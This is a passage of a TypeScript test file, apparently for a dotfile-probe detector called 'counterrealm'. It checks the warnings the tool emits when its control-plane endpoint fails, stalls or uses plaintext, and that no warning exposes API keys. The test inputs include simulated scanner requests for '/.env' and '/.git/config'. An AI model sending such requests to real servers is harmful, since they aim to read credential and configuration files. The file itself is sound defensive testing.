  assert.equal(auth.length, 1)
  assert.match(auth[0]!, /HTTP 401/)
  assert.match(auth[0]!, /COUNTERREALM_API_KEY/)

  plane.behaviour.mode = 'ok'
  const unreachable = app({ endpoint: 'http://127.0.0.1:1', dotfiles: true })
  for (let i = 0; i < 5; i++) await unreachable.send(`/.env.${i}`, '203.0.113.96')
  await unreachable.settled()
  assert.equal(warnings(warn).filter((line) => /could not be reached/.test(line)).length, 1)

  plane.behaviour.mode = 'stall'
  const slow = app({ dotfiles: true })
  await slow.send('/', '203.0.113.97')
  await slow.settled()
  await Promise.all([slow.send('/.env', '203.0.113.97'), slow.send('/.git/config', '203.0.113.97')])
  await slow.settled()
  assert.equal(warnings(warn).filter((line) => /did not answer in time/.test(line)).length, 1)

  plane.behaviour.mode = '503'
  const failing = app({ dotfiles: true })
  for (let i = 0; i < 3; i++) await failing.send(`/.env.${i}`, '203.0.113.98')
  await failing.settled()
  assert.equal(warnings(warn).filter((line) => /answered HTTP 503/.test(line)).length, 1)

  // A plaintext endpoint off this machine is called out as well.
  // (Only the context is built here, so nothing is sent to that name.)
  await new Engine({ apiKey: KEY_A, endpoint: 'http://control-plane.example:9' }).context()
  await new Engine({ apiKey: KEY_A, endpoint: 'http://localhost:8080' }).context()
  await new Engine({ apiKey: KEY_A, endpoint: 'http://[fd00:db8::3]:8080' }).context()
  await new Engine({ apiKey: KEY_A, endpoint: 'https://control-plane.example' }).context()
  assert.equal(warnings(warn).filter((line) => /travel unencrypted/.test(line)).length, 1)

  for (const line of warnings(warn)) {
    assert.ok(line.startsWith('[counterrealm] '), line)
    assert.ok(!line.includes(KEY_A) && !line.includes(keys.authToken), 'a warning contains key material')
    assert.doesNotMatch(line, /Bearer|127\.0\.0\.1:\d+/)
  }
})
